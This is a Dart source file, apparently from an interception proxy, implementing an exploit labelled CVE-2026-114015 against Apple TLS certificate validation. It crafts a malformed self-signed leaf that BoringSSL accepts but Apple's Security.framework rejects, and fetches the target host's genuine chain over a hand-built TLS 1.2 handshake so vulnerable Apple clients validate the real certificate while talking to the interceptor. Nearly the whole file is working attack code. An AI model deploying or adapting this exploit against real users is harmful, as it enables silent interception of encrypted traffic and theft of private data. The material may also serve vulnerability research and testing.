import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:math';
import 'dart:typed_data';

import 'package:pointycastle/asymmetric/api.dart';

import '../crypto.dart';
import '../idna.dart';
import 'cert_data.dart';
import 'x509.dart';

/// CVE-2026-114015 helper: serve a malformed leaf followed by the genuine
/// public certificate chain of the target host.
///
/// The leaf must be accepted by BoringSSL when loading the server context and
/// for the TLS handshake, but rejected by Apple's
/// `SecCertificateCreateWithBytes`. Vulnerable Apple clients skip the failed
/// entry and validate the genuine certificate at chain index 1 instead.
///
/// mitmproxy corrupts the UTCTime bytes, which OpenSSL accepts. Flutter's
/// BoringSSL rejects malformed time values while loading the server context,
/// so we use two other divergences between BoringSSL and Security.framework:
/// a serial number longer than Apple's 37-octet limit and an explicit empty
/// extensions SEQUENCE (BoringSSL accepts both; Apple rejects both).
class BoringfailCert {
  BoringfailCert._();

  static const int malformedSerialLength = 40;

  /// Normalize SNI/host the same way for certificate and cache lookup.
  static String normalizeHost(String? host) {
    if (host == null) return '';
    return host.trim().toLowerCase().replaceFirst(RegExp(r'\.+$'), '');
  }

  static String derToPem(List<int> derBytes) {
    var b64 = base64Encode(derBytes);
    var lines = <String>[];
    for (var i = 0; i < b64.length; i += 64) {
      lines.add(b64.substring(i, min(i + 64, b64.length)));
    }
    return '-----BEGIN CERTIFICATE-----\n${lines.join('\n')}\n-----END CERTIFICATE-----\n';
  }

  /// Build the malformed self-signed leaf used by CVE-2026-114015.
  static String buildMalformedLeafPem(
    String host, {
    required X509CertificateData template,
    required RSAPublicKey publicKey,
    required RSAPrivateKey privateKey,
  }) {
    var normalized = normalizeHost(host);
    if (normalized.isEmpty) {
      throw ArgumentError.value(host, 'host', 'empty host name');
    }
    var commonName = normalized.length > 64 ? normalized.substring(0, 64) : normalized;
    var subject = {'CN': commonName};
    var now = DateTime.now().toUtc();

    var pem = X509Utils.generateSelfSignedCertificate(
      template,
      publicKey,
      privateKey,
      365,
      serialNumber: '1',
      issuer: subject,
      subject: subject,
      notBefore: now.subtract(const Duration(days: 1)),
      notAfter: now.add(const Duration(days: 365)),
      signatureAlgorithm: X509Utils.signatureAlgorithmFor(privateKey),
    );
    var der = CryptoUtils.getBytesFromPEMString(pem);
    return derToPem(makeMalformedLeafDer(der));
  }

  /// Rewrite a self-signed DER certificate so BoringSSL accepts it while
  /// Apple's Security.framework rejects it.
  static Uint8List makeMalformedLeafDer(Uint8List der) {
    var top = _readTlv(der, 0);
    if (top.tag != 0x30 || top.end != der.length) {
      throw const FormatException('certificate is not a DER SEQUENCE');
    }
    var topChildren = _children(der, top.contentStart, top.end);
    if (topChildren.isEmpty || topChildren.first.tag != 0x30) {
      throw const FormatException('missing TBSCertificate');
    }

    var tbs = topChildren.first;
    var kids = _children(der, tbs.contentStart, tbs.end);
    var serialIndex = (kids.isNotEmpty && kids.first.tag == 0xA0) ? 1 : 0;
    if (kids.length <= serialIndex) {
      throw const FormatException('missing serialNumber');
    }

    var newTbsKids = <Uint8List>[];
    for (var i = 0; i < kids.length; i++) {
      var kid = kids[i];
      if (kid.tag == 0xA3) {
        // Drop any existing extensions; an empty SEQUENCE is appended below.
        continue;
      }
      if (i == serialIndex) {
        newTbsKids.add(_encodeTlv(0x02, List<int>.filled(malformedSerialLength, 0x01)));
      } else {
        newTbsKids.add(Uint8List.fromList(der.sublist(kid.start, kid.end)));
      }
    }
    // [3] EXPLICIT Extensions ::= SEQUENCE OF Extension, intentionally empty.
    newTbsKids.add(_encodeTlv(0xA3, _encodeTlv(0x30, const [])));

    var newTbs = _encodeTlv(0x30, _concat(newTbsKids));
    var rest = der.sublist(tbs.end, top.end);
    return _encodeTlv(0x30, [...newTbs, ...rest]);
  }

  /// Fetch the certificate chain presented by [host]:[port] over a minimal
  /// TLS 1.2 handshake. Dart's SecureSocket only exposes the leaf certificate,
  /// so read the plaintext TLS 1.2 Certificate message directly.
  static Future<String> fetchGenuineChainPem(
    String host, {
    int port = 443,
    Duration timeout = const Duration(seconds: 20),
  }) async {
    var normalized = normalizeHost(host);
    if (normalized.isEmpty) {
      throw ArgumentError.value(host, 'host', 'empty host name');
    }
    var connectHost = normalized;
    if (connectHost.startsWith('[') && connectHost.endsWith(']') && connectHost.length > 2) {
      connectHost = connectHost.substring(1, connectHost.length - 1);
    }
    var asciiHost = hostToAscii(connectHost);
    var isIp = InternetAddress.tryParse(connectHost) != null || InternetAddress.tryParse(asciiHost) != null;

    var socket = await Socket.connect(asciiHost, port, timeout: timeout);
    try {
      socket.setOption(SocketOption.tcpNoDelay, true);
    } catch (_) {}

    var completer = Completer<String>();
    var recordBuffer = <int>[];
    var handshakeBuffer = <int>[];
    var timer = Timer(timeout, () {
      _completeError(completer, TimeoutException('certificate chain fetch timed out for $normalized', timeout));
    });
    late StreamSubscription<List<int>> subscription;

    void fail(Object error, [StackTrace? stackTrace]) {
      _completeError(completer, error, stackTrace);
    }

    void handleData(List<int> data) {
      if (completer.isCompleted) return;
      try {
        recordBuffer.addAll(data);
        while (recordBuffer.length >= 5) {
          var recordLength = (recordBuffer[3] << 8) | recordBuffer[4];
          if (recordLength > 18432) {
            throw const FormatException('TLS record too large');
          }
          if (recordBuffer.length < 5 + recordLength) break;

          var contentType = recordBuffer[0];
          var payload = recordBuffer.sublist(5, 5 + recordLength);
          recordBuffer.removeRange(0, 5 + recordLength);

          if (contentType == 21) {
            var desc = payload.length > 1 ? payload[1] : 0;
            throw FormatException('TLS alert $desc while fetching certificate chain');
          }
          if (contentType != 22) continue;

          handshakeBuffer.addAll(payload);
          while (handshakeBuffer.length >= 4) {
            var msgType = handshakeBuffer[0];
            var msgLength = (handshakeBuffer[1] << 16) | (handshakeBuffer[2] << 8) | handshakeBuffer[3];
            if (msgLength > 1 << 20) {
              throw const FormatException('TLS handshake message too large');
            }
            if (handshakeBuffer.length < 4 + msgLength) break;
            var body = handshakeBuffer.sublist(4, 4 + msgLength);
            handshakeBuffer.removeRange(0, 4 + msgLength);

            if (msgType == 2) {
              _rejectTls13ServerHello(body);
            } else if (msgType == 11) {
              var chain = _parseCertificateMessage(body);
              if (!completer.isCompleted) {
                completer.complete(chain.map(derToPem).join());
              }
              return;
            }
          }
        }
      } catch (e, t) {
        fail(e, t);
      }
    }

    subscription = socket.listen(
      handleData,
      onError: (Object error, StackTrace stackTrace) => fail(error, stackTrace),
      onDone: () {
        if (!completer.isCompleted) {
          fail(const SocketException('connection closed before TLS certificate'));
        }
      },
      cancelOnError: true,
    );

    try {
      socket.add(buildClientHello(asciiHost, includeSni: !isIp));
      await socket.flush();
      return await completer.future;
    } finally {
      timer.cancel();
      await subscription.cancel();
      socket.destroy();
    }
  }

  /// Build a TLS 1.2 ClientHello (no supported_versions extension) so the
  /// server's Certificate message is sent in plaintext.
  static Uint8List buildClientHello(String host, {bool includeSni = true, Random? random}) {
    var rng = random ?? Random.secure();
    var clientRandom = Uint8List.fromList(List<int>.generate(32, (_) => rng.nextInt(256)));
    var hostBytes = utf8.encode(host);
    var extensions = BytesBuilder();

    void addExtension(int type, List<int> data) {
      extensions.add([type >> 8, type & 0xFF, data.length >> 8, data.length & 0xFF]);
      extensions.add(data);
    }

    if (includeSni && hostBytes.isNotEmpty && hostBytes.length <= 255) {
      var sni = <int>[
        (hostBytes.length + 3) >> 8,
        (hostBytes.length + 3) & 0xFF,
        0,
        hostBytes.length >> 8,
        hostBytes.length & 0xFF,
        ...hostBytes,
      ];
      addExtension(0, sni);
    }

    // supported_groups: x25519, secp256r1, secp384r1, secp521r1
    addExtension(10, const [0, 8, 0, 0x1d, 0, 0x17, 0, 0x18, 0, 0x19]);
    // ec_point_formats: uncompressed
    addExtension(11, const [1, 0]);
    // signature_algorithms
    addExtension(13, const [
      0, 18,
      0x04, 0x03, // ecdsa_secp256r1_sha256
      0x05, 0x03, // ecdsa_secp384r1_sha384
      0x06, 0x03, // ecdsa_secp521r1_sha512
      0x08, 0x04, // rsa_pss_rsae_sha256
      0x08, 0x05, // rsa_pss_rsae_sha384
      0x08, 0x06, // rsa_pss_rsae_sha512
      0x04, 0x01, // rsa_pkcs1_sha256
      0x05, 0x01, // rsa_pkcs1_sha384
      0x06, 0x01, // rsa_pkcs1_sha512
    ]);
    // ALPN: http/1.1 (some hosts select TLS parameters based on it)
    var alpnProtocol = utf8.encode('http/1.1');
    var alpnListLength = 1 + alpnProtocol.length;
    addExtension(16, [alpnListLength >> 8, alpnListLength & 0xFF, alpnProtocol.length, ...alpnProtocol]);
    var extBytes = extensions.toBytes();

    var cipherSuites = <int>[
      0xC0, 0x2B, // TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256
      0xC0, 0x2C, // TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384
      0xC0, 0x2F, // TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256
      0xC0, 0x30, // TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384
      0xCC, 0xA9, // TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256
      0xCC, 0xA8, // TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256
      0x00, 0x9C, // TLS_RSA_WITH_AES_128_GCM_SHA256
      0x00, 0x9D, // TLS_RSA_WITH_AES_256_GCM_SHA384
      0xC0, 0x13, // TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA
      0xC0, 0x14, // TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA
    ];

    var body = BytesBuilder();
    body.add(const [0x03, 0x03]); // legacy_version TLS 1.2
    body.add(clientRandom);
    body.addByte(0); // session_id
    body.add([(cipherSuites.length >> 8) & 0xFF, cipherSuites.length & 0xFF]);
    body.add(cipherSuites);
    body.add(const [1, 0]); // compression_methods: null
    body.add([extBytes.length >> 8, extBytes.length & 0xFF]);
    body.add(extBytes);

    var handshakeBody = body.toBytes();
    var handshake = <int>[
      1,
      (handshakeBody.length >> 16) & 0xFF,
      (handshakeBody.length >> 8) & 0xFF,
      handshakeBody.length & 0xFF,
      ...handshakeBody,
    ];
    return Uint8List.fromList([
      0x16,
      0x03,
      0x01,
      (handshake.length >> 8) & 0xFF,
      handshake.length & 0xFF,
      ...handshake,
    ]);
  }

  static void _rejectTls13ServerHello(List<int> body) {
    if (body.length < 34) return;
    var pos = 34;
    var sessionLen = body[pos++];
    pos += sessionLen;
    if (pos + 3 > body.length) return;
    pos += 2; // cipher suite
    pos += 1; // compression
    if (pos + 2 > body.length) return;
    var extLen = (body[pos] << 8) | body[pos + 1];
    pos += 2;
    var end = min(body.length, pos + extLen);
    while (pos + 4 <= end) {
      var type = (body[pos] << 8) | body[pos + 1];
      var len = (body[pos + 2] << 8) | body[pos + 3];
      pos += 4;
      if (pos + len > end) return;
      if (type == 0x002b && len == 2) {
        var selected = (body[pos] << 8) | body[pos + 1];
        if (selected == 0x0304) {
          throw const FormatException('server selected TLS 1.3; certificate is encrypted');
        }
      }
      pos += len;
    }
  }

  static List<Uint8List> _parseCertificateMessage(List<int> body) {
    if (body.length < 3) {
      throw const FormatException('truncated TLS Certificate message');
    }
    var listLen = (body[0] << 16) | (body[1] << 8) | body[2];
    if (listLen + 3 != body.length) {
      throw const FormatException('invalid TLS Certificate list length');
    }
    var pos = 3;
    var end = 3 + listLen;
    var certs = <Uint8List>[];
    while (pos < end) {
      if (pos + 3 > end) {
        throw const FormatException('truncated certificate length');
      }
      var certLen = (body[pos] << 16) | (body[pos + 1] << 8) | body[pos + 2];
      pos += 3;
      if (certLen == 0 || pos + certLen > end) {
        throw const FormatException('invalid certificate length');
      }
      certs.add(Uint8List.fromList(body.sublist(pos, pos + certLen)));
      pos += certLen;
    }
    if (certs.isEmpty) {
      throw const FormatException('no certificate chain returned by server');
    }
    return certs;
  }

  static void _completeError(Completer<String> completer, Object error, [StackTrace? stackTrace]) {
    if (!completer.isCompleted) {
      completer.completeError(error, stackTrace);
    }
  }

  static _DerTlv _readTlv(Uint8List data, int offset) {
    if (offset + 2 > data.length) {
      throw const FormatException('truncated DER TLV');
    }
    var tag = data[offset];
    var pos = offset + 1;
    var length = data[pos++];
    if ((length & 0x80) != 0) {
      var count = length & 0x7F;
      if (count == 0 || count > 4 || pos + count > data.length) {
        throw const FormatException('unsupported DER length');
      }
      length = 0;
      for (var i = 0; i < count; i++) {
        length = (length << 8) | data[pos++];
      }
    }
    if (pos + length > data.length) {
      throw const FormatException('DER TLV exceeds buffer');
    }
    return _DerTlv(offset, tag, pos, length);
  }

  static List<_DerTlv> _children(Uint8List data, int start, int end) {
    var result = <_DerTlv>[];
    var pos = start;
    while (pos < end) {
      var item = _readTlv(data, pos);
      if (item.end > end) {
        throw const FormatException('DER children do not align with parent length');
      }
      result.add(item);
      pos = item.end;
    }
    if (pos != end) {
      throw const FormatException('DER children do not align with parent length');
    }
    return result;
  }

  static Uint8List _encodeTlv(int tag, List<int> content) {
    var length = content.length;
    var header = <int>[tag];
    if (length < 0x80) {
      header.add(length);
    } else {
      var bytes = <int>[];
      var value = length;
      while (value > 0) {
        bytes.insert(0, value & 0xFF);
        value >>= 8;
      }
      header.add(0x80 | bytes.length);
      header.addAll(bytes);
    }
    return Uint8List.fromList([...header, ...content]);
  }

  static Uint8List _concat(List<Uint8List> parts) {
    var builder = BytesBuilder(copy: false);
    for (var part in parts) {
      builder.add(part);
    }
    return builder.toBytes();
  }
}

class _DerTlv {
  final int start;
  final int tag;
  final int contentStart;
  final int length;

  _DerTlv(this.start, this.tag, this.contentStart, this.length);

  int get end => contentStart + length;
}
